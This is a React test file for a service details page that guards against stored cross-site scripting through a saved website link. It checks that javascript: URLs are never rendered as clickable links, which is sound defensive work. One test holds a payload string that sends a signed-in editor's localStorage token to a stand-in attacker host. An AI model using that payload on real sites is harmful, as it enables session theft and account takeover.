import { describe, it, expect } from 'vitest'
import { render, screen } from '@testing-library/react'
import { MemoryRouter, Route, Routes } from 'react-router-dom'
import { http, HttpResponse } from 'msw'
import { server } from '../../../test/mocks/server'
import { ServiceDetails } from '../ServiceDetails'

// A team leader can save any text as a service's website, and the API stored it
// unchecked. The service page rendered it as <a href={website}>, and React 18 lets
// a javascript: URL through, so a visitor's click ran the stored script on this
// site, where a signed-in editor's token sits in storage (acs_token).
// Found by the OWASP review, 2026-12-14.
//
// What must hold: a link built from stored data opens a web page, an email or a
// call, never a script.

const ID = '6a87a320b50dca029dd1ccbf'
const SAFE_SCHEMES = new Set(['http:', 'https:', 'mailto:', 'tel:'])

function serveService(website: string) {
  server.use(
    http.get('*/api/services/public/:id', () =>
      HttpResponse.json({
        success: true,
        data: { _id: ID, name: 'Food Pantry', type: 'food_bank', status: 'active', contactInfo: { website } },
      })
    ),
    http.get('*/api/services/public', () => HttpResponse.json({ success: true, data: [], count: 0 }))
  )
}

async function renderServicePage() {
  render(
    <MemoryRouter initialEntries={[`/services/${ID}`]}>
      <Routes>
        <Route path="/services/:id" element={<ServiceDetails />} />
      </Routes>
    </MemoryRouter>
  )
  await screen.findAllByText('Food Pantry')
}

// Every link and embedded frame on the page whose scheme is not a web page, email or call.
function linksThatRunCode(): string[] {
  const targets = [
    ...Array.from(document.querySelectorAll('a[href]'), (a) => a.getAttribute('href') ?? ''),
    ...Array.from(document.querySelectorAll('iframe[src]'), (f) => f.getAttribute('src') ?? ''),
  ]
  return targets.filter((target) => {
    try {
      return !SAFE_SCHEMES.has(new URL(target, window.location.href).protocol)
    } catch {
      return false // the browser cannot follow a URL it cannot parse
    }
  })
}

describe('service page: the website link', () => {
  it('shows a stored javascript: website as text, not as a link that runs it', async () => {
    const payload = "javascript:fetch('https://evil.invalid/?t='+localStorage.acs_token)"
    serveService(payload)

    await renderServicePage()

    expect(linksThatRunCode()).toEqual([])
    expect(screen.getByText(payload).closest('a[href]')).toBeNull()
  })

  it('links a stored https website', async () => {
    serveService('https://foodpantry.example.org')

    await renderServicePage()

    expect(screen.getByText('https://foodpantry.example.org').closest('a')).toHaveAttribute(
      'href',
      'https://foodpantry.example.org'
    )
    expect(linksThatRunCode()).toEqual([])
  })
})
